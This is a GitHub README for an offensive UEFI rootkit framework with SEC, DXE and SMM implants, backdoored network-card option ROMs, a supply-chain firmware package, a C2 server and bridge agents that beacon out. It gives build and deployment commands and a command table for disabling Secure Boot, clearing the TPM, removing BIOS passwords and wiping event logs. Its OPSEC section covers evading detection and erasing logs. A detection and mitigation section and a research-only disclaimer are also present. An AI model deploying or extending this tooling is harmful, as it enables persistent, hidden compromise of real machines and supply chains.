# UEFI Rootkit - Tier-0 Firmware Persistence Framework

<div align="center">

![License](https://img.shields.io/badge/license-Research%20Only-red)
![Platform](https://img.shields.io/badge/platform-x86__64%20UEFI-blue)
![Status](https://img.shields.io/badge/status-Phase%2011%20Complete-green)
![Privilege](https://img.shields.io/badge/privilege-Ring%20%E2%88%922%20(SMM)-purple)

**Advanced firmware-level rootkit framework for authorized security research and red team operations**

[Features](#features) • [Architecture](#architecture) • [Installation](#installation) • [Usage](#usage) • [Documentation](#documentation) • [Legal](#legal--ethical-considerations)

</div>

---

## ⚠️ Legal Disclaimer

**THIS FRAMEWORK IS FOR AUTHORIZED SECURITY RESEARCH ONLY**

This project is intended exclusively for:
- ✅ Authorized penetration testing engagements
- ✅ Security research with explicit written permission
- ✅ Educational purposes in controlled laboratory environments
- ✅ Defensive security training and awareness
- ✅ CTF competitions and authorized challenges

**Unauthorized use of this software is illegal and constitutes a serious crime under:**
- Computer Fraud and Abuse Act (CFAA) - United States
- Computer Misuse Act - United Kingdom  
- European Cybercrime Convention
- Similar laws in virtually all jurisdictions worldwide

The authors assume **NO LIABILITY** for misuse of this framework. By downloading, compiling, or executing this code, you agree to use it only in authorized contexts with explicit permission.

---

## 📋 Table of Contents

- [Overview](#overview)
- [Features](#features)
- [Architecture](#architecture)
- [Supported Platforms](#supported-platforms)
- [Prerequisites](#prerequisites)
- [Installation](#installation)
- [Quick Start](#quick-start)
- [Usage](#usage)
  - [Building Components](#building-components)
  - [Supply Chain Package](#supply-chain-package)
  - [C2 Infrastructure](#c2-infrastructure)
  - [Bridge Agents](#bridge-agents)
  - [NVRAM Commands](#nvram-commands)
- [Project Structure](#project-structure)
- [Documentation](#documentation)
- [Detection & Mitigation](#detection--mitigation)
- [OPSEC Guidelines](#opsec-guidelines)
- [Contributing](#contributing)
- [License](#license)
- [Acknowledgments](#acknowledgments)

---

## 🎯 Overview

This project implements a **production-grade firmware rootkit** targeting Intel x86_64 UEFI systems with comprehensive supply chain interdiction capabilities. The framework achieves **Tier-0 pre-boot persistence** by executing BEFORE hardware security mechanisms engage, preventing SPI flash lockdown, Boot Guard activation, and SMM protections.

### What Makes This Different

Unlike traditional rootkits that operate at the operating system or kernel level:

- ✅ **Executes before Boot Guard** - Firmware-level persistence before authenticated boot
- ✅ **Survives OS reinstallation** - Resides in SPI flash, not on disk
- ✅ **SMM Ring -2 access** - Highest x86 privilege level, invisible to OS
- ✅ **Pre-lockdown execution** - Runs 50-200ms after power-on, before security locks
- ✅ **Supply chain ready** - Automated firmware and Option ROM injection
- ✅ **Production C2 infrastructure** - Full-featured command & control system

---

## 🚀 Features

### Core Capabilities

| Layer | Component | Capability |
|-------|-----------|------------|
| **Tier-0 (SEC)** | `ImplantSec.efi` | SEC phase implant (1.3KB), SPI unlock, Boot Guard bypass |
| **Tier-1 (DXE)** | `ImplantDxe.efi` | PCI Option ROM hooks, SetVariable() interception |
| **Tier-1 (DXE)** | `ImplantDxeControl.efi` | NVRAM C2 interface with 12 remote commands |
| **Tier-2 (SMM)** | `ImplantSmm.efi` | Ring -2 persistence, periodic SPI enforcement |
| **Supply Chain** | Firmware Builder | Automated 4-layer firmware injection pipeline |
| **Supply Chain** | Option ROM Builder | Compromised PCI Option ROMs (I210, RTL8168, I350) |
| **C2 Server** | Flask Backend | REST API + WebSocket with JWT+TOTP authentication |
| **C2 Dashboard** | React Frontend | Real-time device tracking with D3.js visualization |
| **Bridge Agents** | `uefi_beacond` | Linux NVRAM → HTTPS bridge |
| **Bridge Agents** | `wmi_collector` | Windows WMI → HTTPS bridge |

### Security Features

- 🔐 **ChaCha20/AES-256 Encryption** - End-to-end encrypted C2 communications
- 🔑 **JWT + TOTP 2FA** - Multi-factor authentication for operators
- 📊 **Audit Logging** - Comprehensive operation tracking
- 🎯 **Self-Destruct Capability** - Scorched earth anti-forensics
- 🌐 **Multi-Channel Exfiltration** - NVRAM, SMBus, ACPI WMI

---

## 🏗️ Architecture

```
┌──────────────────────────────────────────────────────────────────────┐
│ TIER-0: SEC PHASE (ImplantSec.efi) - 50-200ms after power-on       │
│ • Unlock SPI controller (FLOCKDN=0, WRSDIS=0)                       │
│ • Clear Protected Ranges (PR0-PR4)                                  │
│ • Disable Boot Guard (corrupt ACM in FIT table)                     │
│ • Clear SMM locks (SMM_BWP=0, BLE=0)                                │
└──────────────────────────────────────────────────────────────────────┘
                              ↓
┌──────────────────────────────────────────────────────────────────────┐
│ TIER-1: DXE PHASE (ImplantDxe.efi + ImplantDxeControl.efi)         │
│ • PCI Option ROM hooks for network device firmware                  │
│ • NVRAM C2 interface - 12 remote commands via UEFI variables       │
│ • SetVariable() hooking for security bypass                         │
│ • Setup variable manipulation for BIOS settings                     │
└──────────────────────────────────────────────────────────────────────┘
                              ↓
┌──────────────────────────────────────────────────────────────────────┐
│ TIER-2: SMM PHASE (ImplantSmm.efi) - Ring -2                       │
│ • Periodic SPI unlock enforcement (every 64ms)                      │
│ • S3 resume protection and re-infection                             │
│ • Physical memory access from SMM context                           │
│ • Covert C2 channels (SMBus, WMI, NVRAM)                           │
│ • Anti-forensics watchdog with self-destruct                        │
└──────────────────────────────────────────────────────────────────────┘
                              ↓
┌──────────────────────────────────────────────────────────────────────┐
│ USERSPACE AGENTS                                                     │
│ • uefi_beacond (Linux) - NVRAM → HTTPS bridge                       │
│ • wmi_collector (Windows) - WMI → HTTPS bridge                      │
│ • nvram_c2_client (Linux) - Manual command injection tool          │
└──────────────────────────────────────────────────────────────────────┘
                              ↓
┌──────────────────────────────────────────────────────────────────────┐
│ C2 INFRASTRUCTURE (Docker/Native)                                    │
│ • Flask Backend - REST API + WebSocket (JWT+TOTP auth)             │
│ • React Frontend - Real-time dashboard (https://localhost:8040)    │
│ • PostgreSQL/SQLite - Device tracking + audit logs                 │
│ • ChaCha20/AES-256 - End-to-end encrypted C2                       │
└──────────────────────────────────────────────────────────────────────┘
```

---

## 💻 Supported Platforms

### Target Systems (Implant Deployment)

| Platform | Architecture | UEFI Version | Status |
|----------|--------------|--------------|--------|
| **Intel x86_64** | 64-bit | UEFI 2.0+ | ✅ Fully Supported |
| Intel Skylake+ | 64-bit | UEFI 2.5+ | ✅ Tested |
| Intel Kaby Lake+ | 64-bit | UEFI 2.6+ | ✅ Tested |
| AMD64 | 64-bit | UEFI 2.0+ | ⚠️ Experimental |
| ARM64 | 64-bit | UEFI 2.0+ | ❌ Not Supported |

### Development/C2 Operating Systems

| OS | Build Support | C2 Server | Bridge Agent |
|----|---------------|-----------|--------------|
| **Ubuntu 22.04 LTS** | ✅ Primary | ✅ Full | ✅ uefi_beacond |
| **Ubuntu 20.04 LTS** | ✅ Full | ✅ Full | ✅ uefi_beacond |
| **Debian 11/12** | ✅ Full | ✅ Full | ✅ uefi_beacond |
| **Fedora 38+** | ✅ Full | ✅ Full | ✅ uefi_beacond |
| **Arch Linux** | ✅ Full | ✅ Full | ✅ uefi_beacond |
| **Kali Linux** | ✅ Full | ✅ Full | ✅ uefi_beacond |
| **Windows 10/11** | ⚠️ WSL2 Only | ⚠️ WSL2 Only | ✅ wmi_collector |
| **macOS** | ❌ Not Supported | ❌ Not Supported | ❌ Not Supported |

### Tested Hardware

- ✅ Lenovo ThinkPad T480s (Intel KBL-R)
- ✅ Dell OptiPlex 7050 (Intel KBL)
- ✅ HP EliteBook 840 G5 (Intel KBL-R)
- ✅ Gigabyte Z390 AORUS PRO
- ✅ QEMU/KVM with OVMF firmware

---

## 📦 Prerequisites

### Build Environment

```bash
# Ubuntu/Debian
sudo apt update
sudo apt install -y \
    build-essential \
    gcc \
    g++ \
    make \
    nasm \
    iasl \
    uuid-dev \
    git \
    python3 \
    python3-pip \
    nodejs \
    npm

# Fedora/RHEL
sudo dnf install -y \
    gcc \
    gcc-c++ \
    make \
    nasm \
    acpica-tools \
    libuuid-devel \
    git \
    python3 \
    python3-pip \
    nodejs \
    npm

# Arch Linux
sudo pacman -S \
    base-devel \
    gcc \
    nasm \
    acpica \
    util-linux \
    git \
    python \
    python-pip \
    nodejs \
    npm
```

### C2 Server (Docker Deployment)

```bash
# Docker
sudo apt install -y docker.io docker-compose

# OR Podman (alternative)
sudo apt install -y podman podman-compose
```

### C2 Server (Native Development)

```bash
# Python virtual environment
sudo apt install -y python3-venv

# Node.js for frontend
sudo apt install -y nodejs npm
```

### Optional Tools

```bash
# QEMU for testing
sudo apt install -y qemu-system-x86 ovmf

# CHIPSEC for validation
sudo pip3 install chipsec

# Firmware analysis tools
sudo apt install -y binwalk uefi-firmware-parser
```

---

## 🔧 Installation

### 1. Clone Repository

```bash
git clone https://github.com/fahad90fa/Uefi-RootKit.git
cd Uefi-RootKit
```

### 2. Initialize EDK2 Submodules

```bash
git submodule update --init --recursive
```

### 3. Build All Components

The automated build script handles everything:

```bash
./run.sh
```

This builds:
- ✅ Kernel module (`physmem_access.ko`)
- ✅ UEFI payloads (`ImplantSec.efi`, `ImplantDxe.efi`, `ImplantDxeControl.efi`, `ImplantSmm.efi`)
- ✅ Firmware injection tools (`fw_injector`, `fit_patcher`, `me_modifier`)
- ✅ NVRAM C2 client (`nvram_c2_client`)
- ✅ SPI flash utilities (`flash_spi`)

### 4. Verify Build

```bash
ls -lh stage2_uefi_payload/*.efi
ls -lh stage3_firmware_injection/{fw_injector,fit_patcher}
ls -lh utils/nvram_c2_client
```

---

## ⚡ Quick Start

### Option 1: Interactive Menu

```bash
./run.sh menu
```

The interactive menu provides:
1. Build all components
2. Build supply chain package
3. Test in QEMU
4. Start C2 server (Docker)
5. Start C2 server (Native Dev Mode)
6. Clean build artifacts
7. Run validation tests

### Option 2: Command Line

**Build Everything:**
```bash
./run.sh
```

**Build Supply Chain Package:**
```bash
./run.sh supply-chain
```

**Test in QEMU:**
```bash
./run.sh qemu
```

**Start C2 Server (Docker):**
```bash
./run.sh web
```

**Start C2 Server (Native Dev Mode):**
```bash
./run.sh web-dev
```

**Stop C2 Server:**
```bash
./run.sh web-stop
```

**Clean Build:**
```bash
./run.sh clean
```

---

## 📚 Usage

### Building Components

#### 1. Build Firmware Implants

```bash
cd stage2_uefi_payload
./build_all.sh
```

Output files:
- `ImplantSec.efi` - SEC phase implant (1.3 KB)
- `ImplantDxe.efi` - DXE driver for Option ROM hooks (1.7 KB)
- `ImplantDxeControl.efi` - NVRAM C2 interface (1.8 KB)
- `ImplantSmm.efi` - SMM ring -2 driver (2.1 KB)

#### 2. Build Firmware Injection Tools

```bash
cd stage3_firmware_injection
make
```

Output files:
- `fw_injector` - UEFI firmware injector
- `fit_patcher` - FIT table manipulation tool
- `me_modifier` - Intel ME modifier
- `flash_spi` - SPI flash read/write utility

#### 3. Build NVRAM C2 Client

```bash
cd utils
gcc -o nvram_c2_client nvram_c2_client.c
```

### Supply Chain Package

Build a complete supply chain infiltration package:

```bash
./run.sh supply-chain
```

This creates `supply_chain_implant_YYYYMMDD_HHMMSS.tar.gz` (~33 MB) containing:

**Firmware:**
- `firmware_final.bin` - 4-layer implanted firmware (ImplantSec + ImplantDxe + ImplantDxeControl + ImplantSmm)
- Automated injection scripts

**PCI Option ROMs:**
- `intel_i210_compromised.rom` - Intel I210 NIC firmware
- `rtl8168_compromised.rom` - Realtek RTL8168 NIC firmware
- `intel_i350_compromised.rom` - Intel I350 NIC firmware

**Deployment Tools:**
- `deploy_firmware.sh` - Automated deployment script
- `validate_implant.sh` - Post-deployment validation

### C2 Infrastructure

#### Docker Deployment (Production)

```bash
cd c2_server

# Generate TLS certificates
mkdir -p backend/certs
openssl req -x509 -newkey rsa:4096 -nodes \
  -keyout backend/certs/server.key \
  -out backend/certs/server.crt \
  -days 365 \
  -subj "/C=US/ST=State/L=City/O=C2/CN=localhost"

# Start with Docker
docker-compose up -d

# Initialize database
docker exec -it c2_backend flask init-db

# Create operator account
docker exec -it c2_backend flask create-operator
```

**Access dashboard:** `https://localhost:8040`

#### Native Development Mode

```bash
# Start services (auto-installs dependencies)
./run.sh web-dev

# Create operator account
./c2_server/create-operator.sh

# Stop services
./run.sh web-stop
```

**Features:**
- ✅ Auto-creates Python virtual environment
- ✅ Auto-installs dependencies (Flask, React, etc.)
- ✅ Generates self-signed TLS certificates
- ✅ SQLite database (no PostgreSQL required)
- ✅ Hot reload for development
- ✅ Opens browser automatically

**Access dashboard:** `https://localhost:8040`

**Login:**
- Username: (created with `create-operator.sh`)
- Password: (set during creation)
- TOTP: Scan QR code with authenticator app

### Bridge Agents

#### Linux Agent (uefi_beacond)

```bash
cd c2_server/agents
make

# Install as systemd service
sudo make install

# Configure C2 server
sudo nano /etc/uefi_beacond.conf
# Edit: C2_SERVER=https://your-c2-server.com

# Start service
sudo systemctl start uefi_beacond
sudo systemctl enable uefi_beacond

# Check status
sudo systemctl status uefi_beacond
sudo journalctl -u uefi_beacond -f
```

**What it does:**
- Monitors `/sys/firmware/efi/efivars/` for NVRAM beacons
- Translates NVRAM commands to HTTPS requests
- Forwards responses back to NVRAM
- Runs as background daemon

#### Windows Agent (wmi_collector)

```cmd
# Build (requires Visual Studio)
cd c2_server\agents
cl /EHsc wmi_collector.c /link Ole32.lib OleAut32.lib Wbemuuid.lib

# Install as Windows Service
wmi_collector.exe install

# Configure registry
reg add "HKLM\SYSTEM\CurrentControlSet\Services\WmiCollector\Parameters" ^
  /v C2Server /t REG_SZ /d "https://your-c2-server.com" /f

# Start service
sc start WmiCollector

# Check status
sc query WmiCollector
```

**What it does:**
- Monitors WMI namespace `root\SmmExfil`
- Translates ACPI WMI events to HTTPS
- Forwards commands back via WMI methods
- Runs as Windows service

### NVRAM Commands

#### Send Commands via NVRAM C2 Client

```bash
cd utils

# Check implant status
sudo ./nvram_c2_client status

# Disable Secure Boot remotely
sudo ./nvram_c2_client disable-secureboot

# Clear TPM configuration
sudo ./nvram_c2_client clear-tpm

# Query SPI lock status
sudo ./nvram_c2_client query-spi-status

# Force SPI unlock via SMM
sudo ./nvram_c2_client force-spi-unlock

# Disable firmware updates
sudo ./nvram_c2_client disable-updates
```

#### Available Commands

| Command | Code | Description |
|---------|------|-------------|
| `disable-secureboot` | 0x01 | Disable UEFI Secure Boot |
| `clear-tpm` | 0x02 | Clear TPM configuration |
| `disable-password` | 0x03 | Remove BIOS setup password |
| `enable-legacy` | 0x04 | Enable legacy boot mode |
| `disable-smm-prot` | 0x05 | Disable SMM write protection |
| `query-spi-status` | 0x06 | Check SPI lock status |
| `force-spi-unlock` | 0x07 | Force SPI unlock via SMM |
| `modify-boot-order` | 0x08 | Change UEFI boot order |
| `disable-uefi-auth` | 0x09 | Disable authenticated variables |
| `enable-test-mode` | 0x0A | Enable UEFI test/debug mode |
| `clear-event-log` | 0x0B | Clear BIOS event log |
| `disable-updates` | 0x0C | Disable firmware updates |

---

## 📁 Project Structure

```
uefi-rootkit/
├── stage0_supply_chain/          # Supply chain weaponization
│   ├── firmware_builder/         # Automated firmware builder
│   │   └── build_supply_chain_firmware.sh
│   └── option_rom_builder/       # PCI Option ROM compromise
│       ├── intel_i210/
│       ├── rtl8168/
│       └── intel_i350/
├── stage1_os_infection/          # Physical memory access
│   └── physmem_access.ko         # /dev/physmem kernel driver
├── stage2_uefi_payload/          # Firmware implants
│   ├── ImplantSec/               # SEC phase implant
│   ├── ImplantDxe/               # DXE driver
│   ├── ImplantDxeControl/        # NVRAM C2 interface
│   ├── ImplantSmm/               # SMM driver
│   └── build_all.sh
├── stage3_firmware_injection/    # Firmware modification tools
│   ├── fw_injector.c             # UEFI firmware injector
│   ├── fit_patcher.c             # FIT table manipulator
│   ├── me_modifier.c             # Intel ME modifier
│   ├── spi_controller.c          # SPI flash interface
│   └── Makefile
├── utils/                        # Operational tools
│   ├── nvram_c2_client.c         # NVRAM command client
│   ├── tier0_validator.sh        # Validation framework
│   └── flash_spi.c               # SPI flash utility
├── c2_server/                    # C2 infrastructure
│   ├── backend/                  # Flask API server
│   │   ├── app.py                # Main server (671 lines)
│   │   ├── models.py             # Database models
│   │   ├── requirements.txt      # Python dependencies
│   │   └── Dockerfile
│   ├── frontend/                 # React dashboard
│   │   ├── src/
│   │   │   ├── components/       # React components
│   │   │   ├── pages/            # Dashboard pages
│   │   │   └── context/          # Auth & WebSocket
│   │   ├── vite.config.js
│   │   ├── package.json
│   │   └── Dockerfile
│   ├── agents/                   # Bridge agents
│   │   ├── uefi_beacond.c        # Linux NVRAM bridge
│   │   ├── wmi_collector.c       # Windows WMI bridge
│   │   └── Makefile
│   ├── docker-compose.yml        # Orchestration
│   ├── create-operator.sh        # Operator creation script
│   └── README.md
├── docs/                         # Documentation
│   ├── TIER0_FRAMEWORK.md        # Technical specification
│   ├── SUPPLY_CHAIN.md           # Supply chain guide
│   ├── PROJECT.md                # Complete overview
│   └── PHASE_*.md                # Development phases
├── qemu/                         # QEMU testing
│   ├── test_firmware.sh
│   └── README.md
├── run.sh                        # Master build script
├── README.md                     # This file
└── .gitignore
```

---

## 📖 Documentation

### Primary Documentation

- **[README.md](README.md)** - This file (quick start and overview)
- **[TIER0_FRAMEWORK.md](docs/TIER0_FRAMEWORK.md)** - Complete technical specification
- **[PROJECT.md](PROJECT.md)** - Detailed project documentation
- **[SUPPLY_CHAIN.md](docs/SUPPLY_CHAIN.md)** - Supply chain weaponization guide

### Component Documentation

- **[c2_server/README.md](c2_server/README.md)** - C2 infrastructure documentation
- **[qemu/README.md](qemu/README.md)** - QEMU testing guide
- **[stage0_supply_chain/README.md](stage0_supply_chain/README.md)** - Supply chain builder

### Phase Summaries

Development was completed in 11 phases:
- Phase 1-3: Foundation (kernel module, EDK2, basic payloads)
- Phase 4: Advanced persistence (Boot Guard, Option ROMs)
- Phase 5: Covert operations (NVRAM C2, SMBus, WMI)
- Phase 6-8: Supply chain automation
- Phase 9: Production deployment package
- Phase 10: Tier-0 SEC phase control
- Phase 11: Enhanced C2 infrastructure

---

## 🛡️ Detection & Mitigation

This framework includes comprehensive detection methods for defenders.

### Detection Indicators

#### Hardware Level

```bash
# Check SPI lock status (should be LOCKED on production systems)
sudo chipsec_main -m common.spi_lock

# Expected: FLOCKDN=1, WRSDIS=1, PR0-PR4 configured
# Compromised: FLOCKDN=0, Protected Ranges cleared
```

#### NVRAM Level

```bash
# Look for suspicious UEFI variables
ls -la /sys/firmware/efi/efivars/ | grep -E "SmmBeacon|SysBiosCtrl"

# Check UEFI variable access
sudo chipsec_main -m common.uefi.access_uefispec
```

#### Network Level

```bash
# Monitor for beaconing patterns (4-7 minute intervals)
tcpdump -i any -w capture.pcap 'tcp port 443'

# Analyze TLS fingerprints
ja3 -r capture.pcap
```

#### Process Level (Linux)

```bash
# Monitor NVRAM access
sudo auditctl -w /sys/firmware/efi/efivars -p wa -k uefi_access
sudo ausearch -k uefi_access

# Check for suspicious processes
lsof | grep efivars
```

#### WMI Level (Windows)

```powershell
# Check for suspicious WMI namespaces
Get-WmiObject -Namespace "root" -Class "__Namespace" | 
  Where-Object {$_.Name -like "SmmExfil*"}
```

### Mitigation Strategies

**1. Hardware Security**
- Intel Boot Guard with production fuses blown
- Hardware write-protect (WP#) pin enabled on SPI flash
- BIOS Guard runtime integrity protection
- Measured Boot with TPM remote attestation

**2. Firmware Security**
- UEFI Secure Boot enabled with custom keys
- Capsule update authentication
- SMM Call-Out protection
- SMRAM locking enforcement

**3. Access Control**
- Restrict efivarfs write access: `mount -o remount,ro /sys/firmware/efi/efivars`
- SELinux/AppArmor policies for WMI access
- Firewall rules blocking unauthorized C2 traffic

**4. Monitoring**
- CHIPSEC integrity checks in SIEM
- TPM PCR monitoring and remote attestation
- NVRAM access logging
- Network behavior analysis (TLS fingerprinting, beaconing detection)

### Validation Script

```bash
sudo ./utils/tier0_validator.sh
```

This script checks for:
- ✅ SPI lock status
- ✅ Protected range configuration
- ✅ Boot Guard status
- ✅ Suspicious NVRAM variables
- ✅ SMM protection status
- ✅ Firmware integrity (PCR values)

---

## 🔒 OPSEC Guidelines

### Network Stealth

- Use domain fronting or CDN for C2 traffic (CloudFlare, Akamai)
- Mimic legitimate TLS fingerprints (Windows Update, Google Chrome)
- Implement beacon jitter (4-7 minute randomized intervals)
- Use long-lived HTTPS connections to reduce handshakes
- DNS tunneling for command channels in restrictive networks

### Host Stealth

- Compile with stripped symbols: `gcc -s -O2`
- Use obfuscated service names: `systemd-timesync-helper`
- Run from memory-only locations: `/dev/shm`
- Clear logs after operations: `journalctl --rotate && journalctl --vacuum-time=1s`
- Disable core dumps: `ulimit -c 0`

### Encryption Best Practices

- Rotate C2 shared keys every 24-48 hours
- Use Hardware Security Module (HSM) for key storage in production
- Never hardcode encryption keys (use environment variables)
- Implement perfect forward secrecy (ephemeral keys)

### Operational Security

- Limit C2 server exposure (VPN-only, IP whitelisting)
- Require TOTP 2FA for all operator accounts
- Maintain comprehensive audit logs
- Implement kill-switch for emergency shutdown
- Use dead drop resolvers (DNS TXT, GitHub Gists) for resilience

---

## 🤝 Contributing

Contributions are welcome for:
- Detection method improvements
- Additional platform support
- Code quality enhancements
- Documentation improvements
- Bug fixes

### Contribution Guidelines

1. Fork the repository
2. Create feature branch: `git checkout -b feature/improvement`
3. Commit changes: `git commit -am 'Add new detection method'`
4. Push to branch: `git push origin feature/improvement`
5. Submit pull request

### Code Style

- C code: Follow Linux kernel coding style
- Python: Follow PEP 8
- JavaScript: Use ESLint with provided config
- Shell scripts: Use ShellCheck for validation

### Testing

All contributions must:
- Pass existing tests
- Include new tests for new features
- Be tested on at least one supported platform
- Not break existing functionality

---

## 📄 License

**Research License - Authorized Use Only**

This software is provided for **authorized security research and educational purposes only**.

Permission is granted to:
- Study the code for educational purposes
- Use in authorized penetration testing engagements with written permission
- Modify for academic research in controlled environments
- Contribute improvements for defensive security awareness

**Prohibited uses:**
- Any unauthorized access to computer systems
- Malicious deployment without explicit authorization
- Use in violation of applicable laws
- Commercial exploitation without permission

THE SOFTWARE IS PROVIDED "AS IS", WITHOUT WARRANTY OF ANY KIND. THE AUTHORS ASSUME NO LIABILITY FOR MISUSE.

---

## 🙏 Acknowledgments

### Research & Inspiration

- **Corey Kallenberg & Xeno Kovah** - LightEater, DarkMatter research
- **Dmytro Oleksiuk** - ThinkPwn, UEFI exploitation research
- **Intel Security** - CHIPSEC framework
- **Nikolaj Schlej** - UEFITool and firmware analysis
- **TianoCore EDK2** - UEFI development environment

### Security Community

- **CanSecWest, Black Hat, DEF CON** - Security conference presentations
- **MITRE ATT&CK** - Firmware persistence techniques (T1542.001)
- **NSA/CISA** - Platform Firmware Resiliency Guidelines
- **UEFI Forum** - UEFI specification and security advisories

### Tools & Libraries

- **CHIPSEC** - Platform security assessment framework
- **UEFITool** - UEFI firmware image viewer and editor
- **QEMU/KVM** - Virtualization for testing
- **Flask** - Python web framework
- **React** - Frontend framework
- **Socket.IO** - Real-time communication

---

## 📞 Contact & Responsible Disclosure

For responsible disclosure of security vulnerabilities:
- **Email:** fahad1562009@gmail.com
- **PGP Key:** Available on repository

For research collaboration or questions:
- **GitHub Issues:** Use issue tracker for bug reports
- **Discussions:** Use GitHub Discussions for general questions

---

## ⚖️ Legal & Ethical Considerations

This framework demonstrates sophisticated attack techniques for **defensive awareness**:

1. **Real-world APT capabilities** - Understanding nation-state threats
2. **Supply chain attack vectors** - Securing hardware procurement
3. **Firmware-level threats** - Justifying hardware security investments
4. **Detection methodologies** - Enabling SOC threat hunting

**Use responsibly. Use legally. Use ethically.**

By using this software, you acknowledge:
- You have explicit authorization for all testing
- You understand applicable laws in your jurisdiction
- You accept full legal responsibility for your actions
- Misuse may result in severe criminal penalties

---

<div align="center">

**Built for defenders, by researchers**

[![GitHub stars](https://img.shields.io/github/stars/fahad90fa/Uefi-RootKit?style=social)](https://github.com/fahad90fa/Uefi-RootKit)
[![GitHub forks](https://img.shields.io/github/forks/fahad90fa/Uefi-RootKit?style=social)](https://github.com/fahad90fa/Uefi-RootKit)

</div>
